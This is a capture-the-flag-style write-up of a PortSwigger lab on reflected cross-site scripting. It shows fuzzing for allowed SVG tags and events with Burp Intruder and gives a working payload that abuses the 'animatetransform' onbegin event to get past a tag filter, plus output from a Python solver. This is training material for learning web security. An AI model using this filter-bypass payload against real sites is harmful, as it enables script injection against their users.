# Lab: Reflected XSS with some SVG markup allowed

### Instructions

This lab has a simple reflected XSS vulnerability. The site is blocking common tags but misses some SVG tags and events.

To solve the lab, perform a cross-site scripting attack that calls the `alert()` function. 

### Solution

Testing a basic XSS payload like:

```html
<script>alert('XSS');</script>
```

We ge the error:

```
"Tag is not allowed"
```

We can use Burp Intruder to attempt bruteforcing tags the application will allow using the list: https://portswigger.net/web-security/cross-site-scripting/cheat-sheet

Kicking off our scan we find that `<svg>` and `<animatetransform>` both return 200.

Let's continue testing in Intruder and update our search string to: `<svg><animatetransform%20§§=1>`

Scanning once more we discover that `onbegin` returns a 200.

We can now search for:

```html
"><svg><animatetransform onbegin=alert(1)>
```

Which solves the lab.

### Python Solution

See `xss_16.py`.

```
┌──(ryan㉿kali)-[~/PortSwigger_Labs/Cross-Site_Scripting/XSS_16_reflected_xss_with_some_svg_markup_allowed]
└─$ python xss_16.py https://0af8004204c33b9c8261e32a0085005b.h1-web-security-academy.net/
[*] Performing XSS to trigger an alert
[+] Payload is: "><svg><animatetransform onbegin=alert(1)>
[+] Lab solved!
```